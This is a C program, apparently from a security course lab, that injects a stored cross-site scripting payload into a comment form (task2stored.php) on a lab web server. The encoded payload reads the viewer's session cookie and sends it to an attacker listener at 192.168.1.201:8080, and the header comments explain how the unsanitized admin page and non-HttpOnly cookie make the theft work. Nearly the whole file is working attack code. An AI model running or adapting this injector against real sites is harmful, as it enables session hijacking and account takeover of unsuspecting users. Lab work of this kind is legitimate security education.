/*
 * ex3_db_insert_stored.c  --  Stored XSS payload injector (attacker client).
 *
 * Run from the attacker-client container (192.168.1.202).
 *
 * task2stored.php stores the POSTed "comment" field in the database using a
 * prepared statement (so there is no SQL injection to exploit -- we simply
 * store our script verbatim). The comment is later rendered UNSANITIZED by
 * AdminViewComments.php (via <?= $row['comment'] ?>), so when the logged-in
 * grader views that page our <script> runs in their browser, reads their
 * session cookie (PHPSESSID is not HttpOnly) and sends it to the attacker
 * server at 192.168.1.201:8080 using the "/?c=<cookie>" contract that
 * ex3_stored.c parses.
 *
 * This program just performs the injection: it sends one HTTP POST to
 * task2stored.php with the url-encoded payload as the "comment" value.
 *
 * Compile (inside the attacker-client container):
 *   gcc -Wall -Wextra -Werror -Wconversion ex3_db_insert_stored.c -o ex3_db_insert_stored
 *
 * Notes:
 *   - No command-line arguments, no libcurl, no system()/execve().
 *   - Nothing is printed on the success path; exit code is 0 on success.
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>

/* ------------------------------------------------------------------------- */
/* Configuration                                                             */
/* ------------------------------------------------------------------------- */

#define WEB_SERVER_IP   "192.168.1.203"
#define WEB_SERVER_PORT 80

/* The vulnerable page that stores the comment. */
#define TARGET_PAGE "task2stored.php"

/* The url-encoded form body. Decoded, the comment is:
 *   <script>new Image().src="http://192.168.1.201:8080/?c="
 *           +encodeURIComponent(document.cookie)</script>
 * The attacker server (192.168.1.201:8080) must be listening to receive it. */
#define POST_BODY \
    "comment=%3Cscript%3Enew%20Image%28%29.src%3D%22http%3A%2F%2F" \
    "192.168.1.201%3A8080%2F%3Fc%3D%22%2BencodeURIComponent%28" \
    "document.cookie%29%3C%2Fscript%3E"

#define REQ_BUF_SIZE 2048
#define IO_BUF_SIZE  4096

/* ------------------------------------------------------------------------- */
/* Helpers                                                                   */
/* ------------------------------------------------------------------------- */

/* Create a TCP socket with the SO_REUSEADDR / SO_REUSEPORT options required
 * by the exercise. On any failure we print to stderr and exit(1). */
static int make_socket(void)
{
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0) {
        fprintf(stderr, "socket() failed...\n");
        exit(1);
    }

    int opt = 1;
    if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt)) < 0) {
        fprintf(stderr, "setsockopt(SO_REUSEADDR) failed...\n");
        close(fd);
        exit(1);
    }
    if (setsockopt(fd, SOL_SOCKET, SO_REUSEPORT, &opt, sizeof(opt)) < 0) {
        fprintf(stderr, "setsockopt(SO_REUSEPORT) failed...\n");
        close(fd);
        exit(1);
    }
    return fd;
}

/* Send the whole buffer, handling partial writes. Returns 0 on success. */
static int send_all(int fd, const char *buf, size_t len)
{
    size_t sent = 0;
    while (sent < len) {
        ssize_t n = send(fd, buf + sent, len - sent, 0);
        if (n < 0) {
            return -1;
        }
        sent += (size_t)n;
    }
    return 0;
}

/* ------------------------------------------------------------------------- */
/* Main                                                                      */
/* ------------------------------------------------------------------------- */

int main(void)
{
    int fd = make_socket();

    struct sockaddr_in srv;
    memset(&srv, 0, sizeof(srv));
    srv.sin_family = AF_INET;
    srv.sin_port = htons((uint16_t)WEB_SERVER_PORT);
    if (inet_pton(AF_INET, WEB_SERVER_IP, &srv.sin_addr) != 1) {
        fprintf(stderr, "inet_pton() failed...\n");
        close(fd);
        exit(1);
    }
    if (connect(fd, (struct sockaddr *)&srv, sizeof(srv)) < 0) {
        fprintf(stderr, "connect() to web server failed...\n");
        close(fd);
        exit(1);
    }

    /* Build and send the POST that stores the payload. */
    const char *body = POST_BODY;
    size_t body_len = strlen(body);

    char request[REQ_BUF_SIZE];
    int len = snprintf(request, sizeof(request),
                       "POST /%s HTTP/1.1\r\n"
                       "Host: %s\r\n"
                       "Content-Type: application/x-www-form-urlencoded\r\n"
                       "Content-Length: %zu\r\n"
                       "Connection: close\r\n"
                       "\r\n"
                       "%s",
                       TARGET_PAGE, WEB_SERVER_IP, body_len, body);
    if (len < 0 || (size_t)len >= sizeof(request)) {
        fprintf(stderr, "request too large...\n");
        close(fd);
        exit(1);
    }
    if (send_all(fd, request, (size_t)len) != 0) {
        fprintf(stderr, "send() to web server failed...\n");
        close(fd);
        exit(1);
    }

    /* Drain the response so the server fully processes the insert. */
    char buf[IO_BUF_SIZE];
    while (recv(fd, buf, sizeof(buf), 0) > 0) {
        /* discard */
    }

    close(fd);
    return 0;
}
